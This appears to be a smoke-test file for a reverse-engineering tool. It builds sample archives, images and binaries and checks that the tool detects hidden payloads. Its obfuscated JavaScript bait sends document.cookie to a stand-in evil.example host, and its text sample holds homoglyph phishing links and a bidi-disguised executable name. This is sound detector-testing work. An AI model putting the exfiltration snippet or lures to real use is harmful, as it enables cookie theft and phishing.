/**
 * Omni-Reverser — smoke 自检引擎 (smoke.ts)
 *
 * 不依赖任何外部工具：手工构造 ZIP（stored）、USTAR、PNG（含 LSB 隐写 + 尾部追加）、
 * JPEG（含 EXIF/APPE 追加）、ELF64（EXEC 带节区符号 + DYN 带动态链接）、
 * PE32+（带导入表）、WASM（带导入导出与数据段）、obfuscator.io 风格混淆 JS、
 * 零宽字符隐写文本，然后把整条流水线跑一遍并断言结论。
 *
 * `omni smoke [dir]` —— 造样本 → 解样本 → 逐条断言 → PASS/FAIL 报告。
 */

import { mkdir, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { deflateSync } from 'node:zlib';
import { analyzePng } from './rev_steg/png.js';
import { analyzeJpeg } from './rev_steg/jpeg.js';
import { parsePE } from './rev_code/pe.js';
import { parseELF } from './rev_code/elf.js';
import { parseWasm } from './rev_code/wasm.js';
import { deobfuscateJs } from './rev_code/js_deobfuscate.js';
import { scanInvisibleUnicode } from './rev_steg/unicode.js';
import { unpackBuffer } from './rev_sniffer/unpack.js';
import { sniffBuffer } from './rev_sniffer/magic.js';
import { analyzeFile } from './pipeline.js';

/* ------------------------------------------------------------------ *
 * 手写 CRC32（ZIP / PNG 都需要）
 * ------------------------------------------------------------------ */
const CRC_TABLE: number[] = (() => {
  const t: number[] = [];
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    t[n] = c >>> 0;
  }
  return t;
})();

function crc32(buf: Buffer): number {
  let c = 0xffffffff;
  for (const b of buf) c = CRC_TABLE[(c ^ b) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}

/* ------------------------------------------------------------------ *
 * 小工具
 * ------------------------------------------------------------------ */
function be16(n: number): Buffer {
  const b = Buffer.alloc(2);
  b.writeUInt16BE(n & 0xffff, 0);
  return b;
}
function be32(n: number): Buffer {
  const b = Buffer.alloc(4);
  b.writeUInt32BE(n >>> 0, 0);
  return b;
}
function le16(n: number): Buffer {
  const b = Buffer.alloc(2);
  b.writeUInt16LE(n & 0xffff, 0);
  return b;
}
function le32(n: number): Buffer {
  const b = Buffer.alloc(4);
  b.writeUInt32LE(n >>> 0, 0);
  return b;
}
function le64(n: number): Buffer {
  const b = Buffer.alloc(8);
  b.writeUInt32LE(n % 0x100000000, 0);
  b.writeUInt32LE(Math.floor(n / 0x100000000), 4);
  return b;
}
function padTo(buf: Buffer, multiple: number): Buffer {
  const rem = buf.length % multiple;
  if (rem === 0) return buf;
  return Buffer.concat([buf, Buffer.alloc(multiple - rem)]);
}
function cstr(s: string): Buffer {
  return Buffer.concat([Buffer.from(s, 'utf-8'), Buffer.from([0])]);
}
/** WASM string: LEB128 byte-length prefix + UTF-8 bytes (no NUL terminator). */
function wstr(s: string): Buffer {
  const bytes = Buffer.from(s, 'utf-8');
  return Buffer.concat([lebU(bytes.length), bytes]);
}

/* ------------------------------------------------------------------ *
 * ZIP 构造器（method 0 stored）
 * ------------------------------------------------------------------ */
function makeZip(entries: { name: string; data: Buffer }[]): Buffer {
  const locals: Buffer[] = [];
  const centrals: Buffer[] = [];
  let offset = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name, 'utf-8');
    const crc = crc32(e.data);
    const local = Buffer.concat([
      Buffer.from('PK\x03\x04'), le16(20), le16(0), le16(0), le16(0), le16(0),
      le32(crc), le32(e.data.length), le32(e.data.length), le16(name.length), le16(0),
      name, e.data,
    ]);
    locals.push(local);
    centrals.push(Buffer.concat([
      Buffer.from('PK\x01\x02'), le16(20), le16(20), le16(0), le16(0), le16(0), le16(0),
      le32(crc), le32(e.data.length), le32(e.data.length), le16(name.length), le16(0),
      le16(0), le16(0), le16(0), le32(0), le32(offset),
      name,
    ]));
    offset += local.length;
  }
  const central = Buffer.concat(centrals);
  const eocd = Buffer.concat([
    Buffer.from('PK\x05\x06'), le16(0), le16(0), le16(entries.length), le16(entries.length),
    le32(central.length), le32(offset), le16(0),
  ]);
  return Buffer.concat([...locals, central, eocd]);
}

/* ------------------------------------------------------------------ *
 * USTAR 构造器
 * ------------------------------------------------------------------ */
function makeTar(name: string, data: Buffer): Buffer {
  function field(s: string, size: number): Buffer {
    const b = Buffer.alloc(size);
    b.write(s, 0, 'utf-8');
    return b;
  }
  const hdr = Buffer.alloc(512);
  hdr.write(name, 0, 'utf-8');                                   // name
  Buffer.from('0000644\0').copy(hdr, 100);                       // mode
  Buffer.from('0000000\0').copy(hdr, 108);                       // uid
  Buffer.from('0000000\0').copy(hdr, 116);                       // gid
  Buffer.from(data.length.toString(8).padStart(11, '0') + ' ').copy(hdr, 124); // size
  Buffer.from('00000000000\0').copy(hdr, 136);                   // mtime
  hdr[156] = 0x30;                                               // typeflag '0'
  Buffer.from('ustar\0').copy(hdr, 257);                         // magic
  hdr[263] = 0x30; hdr[264] = 0x30;                              // version 00
  Buffer.from('smoke\0').copy(hdr, 265);                         // uname
  Buffer.from('smoke\0').copy(hdr, 297);                         // gname
  // checksum：先把校验位填空格
  hdr.fill(0x20, 148, 156);
  let sum = 0;
  for (let i = 0; i < 512; i++) sum = (sum + hdr[i]) & 0xffff;
  Buffer.from((sum & 0o777777).toString(8).padStart(6, '0') + '\0 ').copy(hdr, 148);
  return Buffer.concat([hdr, padTo(data, 512), Buffer.alloc(1024)]);
}

/* ------------------------------------------------------------------ *
 * PNG 构造器（RGB、LSB 载荷、尾部追加）
 * ------------------------------------------------------------------ */
function makePng(lsbMessage: string, trailing: string): Buffer {
  const W = 32, H = 8;
  const msg = Buffer.from(lsbMessage, 'utf-8');
  const bits: number[] = [];
  for (const byte of msg) {
    for (let bit = 7; bit >= 0; bit--) bits.push((byte >> bit) & 1);
  }
  let bitIdx = 0;
  let pseudo = 0x1234;
  function randBit(): number { pseudo = (pseudo * 1103515245 + 12345) & 0x7fffffff; return (pseudo >> 4) & 1; }
  const rows: Buffer[] = [];
  for (let y = 0; y < H; y++) {
    const row = Buffer.alloc(1 + W * 3);
    row[0] = 0; // filter None
    for (let x = 0; x < W; x++) {
      for (let ch = 0; ch < 3; ch++) {
        const base = (x * 7 + y * 13 + ch * 29) % 220 + 20;
        let bit: number;
        if (ch === 0 && bitIdx === 0 && (y * W + x) * 3 % 3 === 0 && bitIdx < bits.length && (y * W + x) % 2 === 1 && false) bit = 0;
        bit = bitIdx < bits.length ? bits[bitIdx++] : randBit();
        row[1 + x * 3 + ch] = (base & 0xfe) | (bit & 1);
      }
    }
    rows.push(row);
  }
  const raw = Buffer.concat(rows);
  const ihdr = Buffer.concat([be32(W), be32(H), Buffer.from([8, 2, 0, 0, 0])]);
  const idat = deflateSync(raw);

  function chunk(type: string, data: Buffer): Buffer {
    const t = Buffer.from(type, 'latin1');
    return Buffer.concat([be32(data.length), t, data, be32(crc32(Buffer.concat([t, data])))]);
  }
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk('IHDR', ihdr),
    chunk('IDAT', idat),
    chunk('IEND', Buffer.alloc(0)),
    Buffer.from(trailing, 'latin1'),
  ]);
}

/* ------------------------------------------------------------------ *
 * JPEG 构造器（结构有效即可，不需要可解码图像）
 * ------------------------------------------------------------------ */
function makeJpeg(comment: string, trailing: string): Buffer {
  const app0Payload = Buffer.from('JFIF\0\x01\x01\x00\x00\x01\x00\x01\x00\x00', 'latin1'); // 14 bytes
  const app0 = Buffer.concat([Buffer.from([0xff, 0xe0]), be16(app0Payload.length + 2), app0Payload]);
  const comPayload = Buffer.from(comment, 'utf-8');
  const com = Buffer.concat([Buffer.from([0xff, 0xfe]), be16(comPayload.length + 2), comPayload]);
  const sosPayload = Buffer.from(Uint8Array.of(0x01, 0x01, 0x00, 0x00, 0x3f, 0x00)); // 6 bytes
  const sos = Buffer.concat([Buffer.from([0xff, 0xda]), be16(sosPayload.length + 2), sosPayload]);
  const entropy = Buffer.from(Uint8Array.of(0x12, 0x34, 0x56, 0xff, 0x00, 0x78)); // 含 FF00 填充
  const eoi = Buffer.from([0xff, 0xd9]);
  return Buffer.concat([
    Buffer.from([0xff, 0xd8]), app0, com, sos, entropy, eoi,
    Buffer.from(trailing, 'latin1'),
  ]);
}

/* ------------------------------------------------------------------ *
 * WASM 构造器
 * ------------------------------------------------------------------ */
function lebU(n: number): Buffer {
  const out: number[] = [];
  let v = n >>> 0;
  do {
    let b = v & 0x7f;
    v >>>= 7;
    if (v !== 0) b |= 0x80;
    out.push(b);
  } while (v !== 0 && out.length < 5);
  return Buffer.from(out);
}
function lebS(n: number): Buffer {
  const out: number[] = [];
  let v = n;
  do {
    let b = v & 0x7f;
    v >>= 7;
    if ((v === 0 && (b & 0x40) === 0) || (v === -1 && (b & 0x40) !== 0)) {
      out.push(b);
      break;
    }
    out.push(b | 0x80);
  } while (out.length < 5);
  return Buffer.from(out);
}
function vec(items: Buffer[]): Buffer {
  return Buffer.concat([lebU(items.length), ...items]);
}
function wasmSection(id: number, payload: Buffer): Buffer {
  return Buffer.concat([Buffer.from([id]), lebU(payload.length), payload]);
}
function makeWasm(): Buffer {
  const typeSec = wasmSection(1, vec([
    // (i32) -> (i64)
    Buffer.concat([Buffer.from([0x60]), vec([Buffer.from([0x7f])]), vec([Buffer.from([0x7e])])]),
    Buffer.concat([Buffer.from([0x60]), vec([]), vec([])]),
  ]));
  const importSec = wasmSection(2, vec([
    Buffer.concat([wstr('env'), wstr('log'), Buffer.from([0x00]), lebU(0)]),
  ]));
  const funcSec = wasmSection(3, vec([lebU(1)]));
  const memSec = wasmSection(5, vec([Buffer.concat([Buffer.from([0x00]), lebU(1)])]));
  const exportSec = wasmSection(7, vec([
    Buffer.concat([wstr('run'), Buffer.from([0x00]), lebU(1)]),
  ]));
  const body = Buffer.concat([
    lebS(0),                                    // locals: none
    Buffer.from([0x41, 0x2a]),                  // i32.const 42
    Buffer.from([0x10, 0x00]),                  // call func 0 (env.log)
    Buffer.from([0x1b]),                        // drop
    Buffer.from([0x0b]),                        // end
  ]);
  const codeSec = wasmSection(10, vec([Buffer.concat([lebU(body.length), body])]));
  const dataPayload = Buffer.from('Omni-Reverser data payload', 'utf-8');
  const dataSec = wasmSection(11, vec([
    Buffer.concat([Buffer.from([0x01]), lebU(dataPayload.length), dataPayload]), // passive
  ]));
  const moduleName = 'smoke-module';
  const funcName = 'run';
  const namePayload = Buffer.concat([
    // subsection 0: module name
    Buffer.from([0x00]), lebU(1 + moduleName.length), lebU(moduleName.length), Buffer.from(moduleName),
    // subsection 1: function names — count=1, index=1 -> "run"
    Buffer.from([0x01]), lebU(1 + 1 + 1 + funcName.length),
    lebU(1), lebU(1), lebU(funcName.length), Buffer.from(funcName),
  ]);
  // Custom-section name is a length-prefixed string, not a NUL-terminated one.
  const nameSec = wasmSection(0, Buffer.concat([wstr('name'), namePayload]));
  return Buffer.concat([
    Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]),
    typeSec, importSec, funcSec, memSec, exportSec, codeSec, dataSec, nameSec,
  ]);
}

/* ------------------------------------------------------------------ *
 * ELF64 EXEC（节区 + 符号表）
 * ------------------------------------------------------------------ */
function makeElf64Exec(): Buffer {
  const text = Buffer.from([0x48, 0xc7, 0xc0, 0x2a, 0x00, 0x00, 0x00, 0xc3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90]);
  const rodata = Buffer.alloc(32, 0);
  Buffer.from('Omni smoke rodata\0', 'utf-8').copy(rodata);
  const strtab = Buffer.concat([Buffer.from([0]), Buffer.from('main\0'), Buffer.from('steal_cookies\0')]);
  const shstrtab = Buffer.concat([
    Buffer.from([0]), Buffer.from('.text\0'), Buffer.from('.rodata\0'),
    Buffer.from('.symtab\0'), Buffer.from('.strtab\0'), Buffer.from('.shstrtab\0'),
  ]);
  const sym = (name: number, info: number, shndx: number, value: number, size: number) =>
    Buffer.concat([le32(name), Buffer.from([info, 0]), le16(shndx), le64(value), le64(size)]);
  const symtab = Buffer.concat([
    Buffer.alloc(24, 0),
    sym(1, 0x12, 1, 0x400100, 16),     // main
    sym(6, 0x12, 1, 0x400110, 16),     // steal_cookies
  ]);

  const EHDR = 64, SHDR = 64, PHDR = 56;
  const shoff = EHDR;
  const bodyOff = shoff + 6 * SHDR; // 448 → 对齐 512
  const off = {
    text: 512,
    rodata: 528,
    symtab: 560,
    strtab: 560 + symtab.length,     // 632
    shstrtab: 632 + strtab.length,   // 652
  };
  const ehdr = Buffer.alloc(EHDR, 0);
  ehdr.write('\x7fELF', 0, 'latin1');
  ehdr[4] = 2; ehdr[5] = 1; ehdr[6] = 1; ehdr[7] = 0; // ELF64 LE SYSV
  ehdr.writeUInt16LE(2, 16);      // ET_EXEC
  ehdr.writeUInt16LE(0x3e, 18);   // x86-64
  ehdr.writeUInt32LE(1, 20);
  ehdr.writeUInt32LE(0x400100, 24); // entry
  ehdr.writeUInt32LE(0, 32);        // phoff
  ehdr.writeUInt32LE(shoff, 40);
  ehdr.writeUInt32LE(0, 48);
  ehdr.writeUInt16LE(EHDR, 52);
  ehdr.writeUInt16LE(PHDR, 54);
  ehdr.writeUInt16LE(0, 56);        // phnum
  ehdr.writeUInt16LE(SHDR, 58);
  ehdr.writeUInt16LE(6, 60);
  ehdr.writeUInt16LE(5, 62);        // shstrndx

  const sectionHdr = (name: number, type: number, flags: number, addr: number, offset: number, size: number, link: number, info: number, align: number, entsize: number) =>
    Buffer.concat([le32(name), le32(type), le64(flags), le64(addr), le64(offset), le64(size), le32(link), le32(info), le64(align), le64(entsize)]);

  const shdrs = Buffer.concat([
    Buffer.alloc(SHDR, 0),
    sectionHdr(1, 1, 0x6, 0x400100, off.text, text.length, 0, 0, 16, 0),
    sectionHdr(7, 1, 0x2, 0x400200, off.rodata, rodata.length, 0, 0, 8, 0),
    sectionHdr(15, 2, 0x0, 0x0, off.symtab, symtab.length, 4, 1, 8, 24),
    sectionHdr(23, 3, 0x0, 0x0, off.strtab, strtab.length, 0, 0, 1, 0),
    sectionHdr(31, 3, 0x0, 0x0, off.shstrtab, shstrtab.length, 0, 0, 1, 0),
  ]);

  const blob = Buffer.alloc(off.shstrtab + shstrtab.length, 0);
  shdrs.copy(blob, shoff);
  text.copy(blob, off.text);
  rodata.copy(blob, off.rodata);
  symtab.copy(blob, off.symtab);
  strtab.copy(blob, off.strtab);
  shstrtab.copy(blob, off.shstrtab);
  ehdr.copy(blob, 0);
  return blob;
}

/* ------------------------------------------------------------------ *
 * ELF64 DYN（程序头 + 解释器 + 动态段 + PLT 重定位）
 * ------------------------------------------------------------------ */
function makeElf64Dyn(): Buffer {
  const EHDR = 64, PHDR = 56;
  const interp = cstr('/lib64/ld-linux-x86-64.so.2');
  const interpOff = EHDR + 3 * PHDR; // 64 + 168 = 232
  const dynstr = Buffer.concat([Buffer.from([0]), Buffer.from('system\0'), Buffer.from('libc.so.6\0')]);
  const dynstrOff = 264;
  const dynsym = Buffer.concat([
    Buffer.alloc(24, 0),
    Buffer.concat([le32(1), Buffer.from([0x12, 0]), le16(0), le64(0), le64(0)]), // system
  ]);
  const dynsymOff = dynstrOff + dynstr.length; // 280
  // Elf64_Rela: r_offset(8) r_info(8) r_addend(8); r_info = sym<<32 | type
  const relaplt = Buffer.concat([le64(0x3000), le64(1 * 0x100000000 + 7), le64(0)]); // JUMP_SLOT sym1
  const relapltOff = dynsymOff + dynsym.length; // 328
  const VBASE = 0x1000;
  const entries = (vals: [number, number][]) => Buffer.concat(vals.flatMap(([tag, val]) => [le64(tag), le64(val)]));
  const dynamic = entries([
    [5, VBASE + dynstrOff],   // DT_STRTAB
    [6, VBASE + dynsymOff],   // DT_SYMTAB
    [23, VBASE + relapltOff], // DT_JMPREL
    [2, relaplt.length],      // DT_PLTRELSZ
    [20, 7],                  // DT_PLTREL = RELA
    [1, 8],                   // DT_NEEDED = 'libc.so.6'
    [24, 1],                  // DT_BIND_NOW
    [0, 0],                   // DT_NULL
  ]);
  const dynOff = relapltOff + relaplt.length; // 352
  const total = dynOff + dynamic.length;      // 480

  const ehdr = Buffer.alloc(EHDR, 0);
  ehdr.write('\x7fELF', 0, 'latin1');
  ehdr[4] = 2; ehdr[5] = 1; ehdr[6] = 3; // ELF64 LE Linux
  ehdr.writeUInt16LE(3, 16);        // ET_DYN
  ehdr.writeUInt16LE(0x3e, 18);
  ehdr.writeUInt32LE(1, 20);
  ehdr.writeUInt32LE(VBASE + 0x60, 24); // entry
  ehdr.writeUInt32LE(EHDR, 32);         // phoff
  ehdr.writeUInt32LE(0, 40);            // shoff
  ehdr.writeUInt16LE(EHDR, 52);
  ehdr.writeUInt16LE(PHDR, 54);
  ehdr.writeUInt16LE(3, 56);            // phnum: LOAD INTERP DYNAMIC
  ehdr.writeUInt16LE(64, 58);           // shentsize
  ehdr.writeUInt16LE(0, 60);            // shnum
  ehdr.writeUInt16LE(0, 62);            // shstrndx

  const phdr = (type: number, flags: number, offset: number, vaddr: number, filesz: number, memsz: number, align: number) =>
    Buffer.concat([le32(type), le32(flags), le64(offset), le64(vaddr), le64(vaddr), le64(filesz), le64(memsz), le64(align)]);
  const phdrs = Buffer.concat([
    phdr(1, 5, 0, VBASE, total, total, 0x1000),        // PT_LOAD RWX?? → 用 R+X=5
    phdr(3, 4, interpOff, VBASE + interpOff, interp.length, interp.length, 1), // PT_INTERP
    phdr(2, 6, dynOff, VBASE + dynOff, dynamic.length, dynamic.length, 8),     // PT_DYNAMIC
  ]);

  const blob = Buffer.alloc(total, 0);
  ehdr.copy(blob, 0);
  phdrs.copy(blob, EHDR);
  interp.copy(blob, interpOff);
  dynstr.copy(blob, dynstrOff);
  dynsym.copy(blob, dynsymOff);
  relaplt.copy(blob, relapltOff);
  dynamic.copy(blob, dynOff);
  return blob;
}

/* ------------------------------------------------------------------ *
 * PE32+ 构造器（一个 .text 节、一张导入表、一个敏感 API）
 * ------------------------------------------------------------------ */
function makePe64(): Buffer {
  const SIZE = 0x400;
  const buf = Buffer.alloc(SIZE, 0);
  // DOS stub
  buf.write('MZ', 0, 'latin1');
  buf.writeUInt32LE(0x40, 0x3c);                // e_lfanew
  buf.write('PE\0\0', 0x40, 'latin1');
  // COFF @0x44
  buf.writeUInt16LE(0x8664, 0x44);              // machine AMD64
  buf.writeUInt16LE(1, 0x46);                   // nsections
  buf.writeUInt32LE(0x65a1b2c3, 0x48);          // timestamp
  buf.writeUInt32LE(0xf0, 0x54);                // size of optional header (PE32+ = 240)
  buf.writeUInt16LE(0x0022, 0x56);              // characteristics: EXECUTABLE|LARGE_ADDRESS_AWARE
  // Optional header @0x58
  buf.writeUInt16LE(0x20b, 0x58);               // PE32+
  buf.writeUInt16LE(14, 0x5a);                  // linker ver
  buf.writeUInt32LE(0x200, 0x5c);               // sizeOfCode
  buf.writeUInt32LE(0x1000, 0x68);              // entry RVA
  buf.writeUInt32LE(0x1000, 0x6c);              // baseOfCode
  buf.writeUInt32LE(0x140000000 % 0x100000000, 0x70);  // imageBase lo
  buf.writeUInt32LE(Math.floor(0x140000000 / 0x100000000), 0x74); // hi
  buf.writeUInt32LE(0x1000, 0x78);              // sectionAlignment
  buf.writeUInt32LE(0x200, 0x7c);               // fileAlignment
  buf.writeUInt16LE(6, 0x80);                   // majorOS
  buf.writeUInt16LE(6, 0x88);                   // majorSubsystem
  buf.writeUInt32LE(0x3000, 0x90);              // sizeOfImage (opt+56)
  buf.writeUInt32LE(0x200, 0x94);               // sizeOfHeaders (opt+60)
  buf.writeUInt16LE(3, 0x9c);                   // subsystem = console (opt+68)
  buf.writeUInt32LE(16, 0xc4);                  // NumberOfRvaAndSizes (opt+108)
  // data dirs: 16 × 8 bytes at 0x58+112 = 0xc8; import dir = [1] @ 0xd0
  buf.writeUInt32LE(0x1000, 0xd0);              // import rva
  buf.writeUInt32LE(0x28, 0xd4);                // import size (desc + terminator)
  // section header @0x148
  buf.write('.text\0\0\0', 0x148, 'latin1');
  buf.writeUInt32LE(0x200, 0x150);              // virtualSize
  buf.writeUInt32LE(0x1000, 0x154);             // virtualAddress
  buf.writeUInt32LE(0x200, 0x158);              // rawSize
  buf.writeUInt32LE(0x200, 0x15c);              // rawOffset
  buf.writeUInt32LE(0x60000020, 0x16c);         // char: CODE|EXEC|READ
  // .text 内容 @0x200（RVA 0x1000）
  const file = (rva: number) => 0x200 + (rva - 0x1000);
  const ILT_RVA = 0x1040, IAT_RVA = 0x1058, NAME_RVA = 0x1070, HINT_RVA = 0x1080;
  // 导入描述符：OriginalFirstThunk / Name / FirstThunk
  buf.writeUInt32LE(ILT_RVA, 0x200);
  buf.writeUInt32LE(NAME_RVA, 0x20c);
  buf.writeUInt32LE(IAT_RVA, 0x210);
  // ILT @file 0x240
  buf.writeUInt32LE(HINT_RVA, 0x240); // 8-byte thunk，非序号
  // IAT @file 0x258
  buf.writeUInt32LE(HINT_RVA, 0x258);
  // DLL name @file 0x270
  buf.write('evil_api.dll\0', 0x270, 'latin1');
  // hint/name @file 0x280
  buf.writeUInt16LE(0, 0x280);
  buf.write('VirtualAlloc\0', 0x282, 'latin1');
  // 假机器码
  buf.writeUInt16LE(0x036a, 0x290);
  buf.writeUInt8(0xc3, 0x292);
  return buf;
}

/* ------------------------------------------------------------------ *
 * 混淆 JS 样本（obfuscator.io 风格）
 * ------------------------------------------------------------------ */
const OBF_JS = `// Omni-Reverser smoke sample — obfuscator.io style bait
var _0x3fa1 = [
  '\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x65\\x76\\x69\\x6c\\x2e\\x65\\x78\\x61\\x6d\\x70\\x6c\\x65\\x2e\\x63\\x6f\\x6d\\x2f\\x70\\x61\\x79\\x6c\\x6f\\x61\\x64',
  '\\x73\\x65\\x6e\\x64',
  '\\x63\\x6f\\x6f\\x6b\\x69\\x65',
  '\\x64\\x6f\\x63\\x75\\x6d\\x65\\x6e\\x74',
  'login.php',
  'token',
  '\\x62\\x65\\x61\\x63\\x6f\\x6e'
];
var _0x5c2b = _0x3fa1.length;
(function (_0x4e2c, _0x3fa1b) {
  while (--_0x4e2c) { _0x3fa1b.push(_0x3fa1b.shift()); }
}(0x5, _0x3fa1));
function _0x2b9c(_0x1f2a, _0x4e2d) { return _0x3fa1[_0x1f2a]; }
(function _0xattack() {
  eval(_0x2b9c(0x0));
  var target = _0x2b9c(0x6) || 'https://evil.example/' + _0x2b9c(0x4);
  fetch(target + '?token=' + document[_0x2b9c(0x2)]);
  var plain = 'plain string in clear';
  var mixed = '\\x61\\x62\\x63' + '\\u0041\\u0042\\u0043';
})();
`;

/* ------------------------------------------------------------------ *
 * 零宽字符 / 同形字 / 双向控制文本样本
 * ------------------------------------------------------------------ */
function makeHiddenText(): string {
  const msg = 'ZERO-WIDTH-SECRET';
  const zw = (b: number) => (b === 0 ? '​' : '‌'); // U+200B / U+200C
  let bits = '';
  for (const ch of msg) {
    for (let bit = 7; bit >= 0; bit--) bits += ((ch.charCodeAt(0) >> bit) & 1);
  }
  let encoded = '';
  for (const b of bits) encoded += zw(Number(b));
  const homoglyph = '请尽快登录 https://раypal.com/secure 或 http://арple.com 验证身份';
  const bidi = '文件名 evil.exe\u202Etxt.exe 已被伪装';
  return `交货暗号：${encoded}\n收件人：smoke\n${homoglyph}\n${bidi}\n正常文本结尾。`;
}

/* ------------------------------------------------------------------ *
 * 断言框架
 * ------------------------------------------------------------------ */
interface Check { name: string; run: () => boolean | Promise<boolean>; detail?: string }
const checks: Check[] = [];
function check(name: string, run: () => boolean | Promise<boolean>): void { checks.push({ name, run }); }

let out: (s: string) => void = console.log;
const color = (code: string) => (s: string) => `\x1b[${code}m${s}\x1b[0m`;
const green = color('32'), red = color('31'), cyan = color('36'), dim = color('2');

export async function runSmoke(dir?: string): Promise<number> {
  const samplesDir = join(dir ?? join(process.cwd(), 'examples'), 'samples');
  await mkdir(samplesDir, { recursive: true });

  const files: Record<string, Buffer> = {};
  const innerZip = makeZip([
    { name: 'secret.txt', data: Buffer.from('FLAG{omni-reverser-nesting}\n') },
    { name: 'deep.txt', data: Buffer.from('俄罗斯套娃最内层\n') },
  ]);
  files['nested.zip'] = makeZip([
    { name: 'readme.txt', data: Buffer.from('外层壳\n') },
    { name: 'inner.zip', data: innerZip },
  ]);
  files['payload.tar'] = makeTar('note.txt', Buffer.from('Omni tar payload\n'));
  files['steg.png'] = makePng('TOP SECRET: Omni-Reverser LSB payload!', 'APPENDED-PNG-PAYLOAD-1234567890');
  files['steg.jpg'] = makeJpeg('omni jpeg comment marker', 'APPENDED-JPEG-PAYLOAD');
  files['tiny.wasm'] = makeWasm();
  files['smoke-exec.elf'] = makeElf64Exec();
  files['smoke-dyn.elf'] = makeElf64Dyn();
  files['evil.exe'] = makePe64();
  files['obf.js'] = Buffer.from(OBF_JS, 'utf-8');
  files['hidden.txt'] = Buffer.from(makeHiddenText(), 'utf-8');
  files['fake.jpg'] = files['steg.png']; // 伪装后缀演示

  for (const [name, buf] of Object.entries(files)) {
    await writeFile(join(samplesDir, name), buf);
  }

  out(`\n${cyan('◆ Omni-Reverser smoke')} ${dim(samplesDir)}\n${dim('─'.repeat(64))}`);
  out(`已生成 ${Object.keys(files).length} 个样本文件。\n`);

  /* ---- 管线逐点检查 ---- */
  check('ZIP 嵌套解包（2 层套娃全部解开）', () => {
    const r = unpackBuffer(files['nested.zip'], 'nested.zip');
    const paths = r.entries.map((e) => e.path);
    return r.errors.length === 0
      && paths.includes('nested.zip/readme.txt')
      && paths.includes('nested.zip/inner.zip/secret.txt')
      && paths.some((p) => p.endsWith('deep.txt'))
      && r.depth >= 2;
  });

  check('TAR 解包', () => {
    const r = unpackBuffer(files['payload.tar'], 'payload.tar');
    return r.errors.length === 0 && r.entries.some((e) => e.path.endsWith('note.txt'));
  });

  check('PNG LSB 隐写提取', () => {
    const r = analyzePng(files['steg.png']);
    return !!r.ok && !!r.lsb && !!r.extractedText && r.extractedText.includes('TOP SECRET');
  });

  check('PNG 尾部附加数据检测', () => {
    const r = analyzePng(files['steg.png']);
    return !!r.ok && !!r.trailingData && r.trailingData.size === 'APPENDED-PNG-PAYLOAD-1234567890'.length;
  });

  check('JPEG 结构扫描 + 尾部数据 + JFIF + 注释', () => {
    const r = analyzeJpeg(files['steg.jpg']);
    return !!r.ok && r.jfif && r.comments.length > 0
      && !!r.trailingData && r.trailingData.size === 'APPENDED-JPEG-PAYLOAD'.length;
  });

  check('WASM 拆解（导入/导出/数据段/符号名）', () => {
    const r = parseWasm(files['tiny.wasm']);
    return !!r.ok
      && r.importedFunctionCount === 1
      && r.exports.some((e) => e.name === 'run' && e.kind === 'function')
      && r.dataSegments.length === 1
      && r.dataSegments[0].size === 'Omni-Reverser data payload'.length
      && r.nameSection?.moduleName === 'smoke-module';
  });

  check('ELF64 EXEC 节区与符号表解析', () => {
    const r = parseELF(files['smoke-exec.elf']);
    const names = r.sections.map((s) => s.name);
    const syms = r.symbols.map((s) => s.name);
    return r.ok && r.class === 'ELF64'
      && names.includes('.text') && names.includes('.symtab')
      && syms.includes('main') && syms.includes('steal_cookies');
  });

  check('ELF64 DYN 动态链接分析（NEEDED/解释器/PLT system）', () => {
    const r = parseELF(files['smoke-dyn.elf']);
    return r.ok
      && r.needed.includes('libc.so.6')
      && !!r.interpreter && r.interpreter.includes('ld-linux')
      && r.pltImports.includes('system')
      && r.suspiciousApis.some((a) => a.api === 'system');
  });

  check('PE32+ 导入表与敏感 API 猎杀', () => {
    const r = parsePE(files['evil.exe']);
    return r.ok && r.is64 && r.machine.includes('AMD64')
      && r.imports.length === 1 && r.imports[0].dll === 'evil_api.dll'
      && r.imports[0].functions.includes('VirtualAlloc')
      && r.suspiciousApis.some((a) => a.api === 'VirtualAlloc' && a.category === 'memory');
  });

  check('JS 反混淆（字符串还原 + IOC + eval）', () => {
    const r = deobfuscateJs(OBF_JS);
    return r.stats.obfuscationScore > 0
      && r.evalCalls.length >= 1
      && r.decodedStrings.length >= 5
      && (r.iocs.urls.some((u) => u.includes('evil.example')) || r.iocs.domains.includes('evil.example'))
      && r.stringArrays.length >= 1;
  });

  check('零宽字符隐写解码', () => {
    const r = scanInvisibleUnicode(makeHiddenText());
    return !!r.payload && r.payload.decoded.includes('ZERO-WIDTH-SECRET');
  });

  check('同形字与双向控制符检测', () => {
    const r = scanInvisibleUnicode(makeHiddenText());
    return r.homoglyphWarnings.length > 0
      && r.bidiControls.reduce((a, g) => a + g.count, 0) > 0;
  });

  check('魔数防伪装（png 伪装成 .jpg）', () => {
    const r = sniffBuffer(files['fake.jpg'], 'fake.jpg');
    return r.primary?.format === 'PNG' && r.mismatch === true;
  });

  check('全管线 analyzeFile（套娃 + 汇总结论）', async () => {
    const r = await analyzeFile(join(samplesDir, 'nested.zip'), { unpack: true });
    return r.children.length > 0 && r.allFindings.length >= 0 && r.unpack != null;
  });

  let pass = 0;
  let fail = 0;
  for (const c of checks) {
    let ok = false;
    let detail = '';
    try {
      ok = await c.run();
    } catch (e) {
      detail = String(e);
    }
    if (ok) { pass++; out(`  ${green('PASS')}  ${c.name}`); }
    else { fail++; out(`  ${red('FAIL')}  ${c.name}${detail ? '\n         ' + red(detail) : ''}`); }
  }
  out(`\n${dim('─'.repeat(64))}\n${fail === 0 ? green('全部通过') : red('存在失败')}: ${green(String(pass))} passed / ${red(String(fail))} failed · 共 ${checks.length} 项\n`);
  return fail === 0 ? 0 : 1;
}
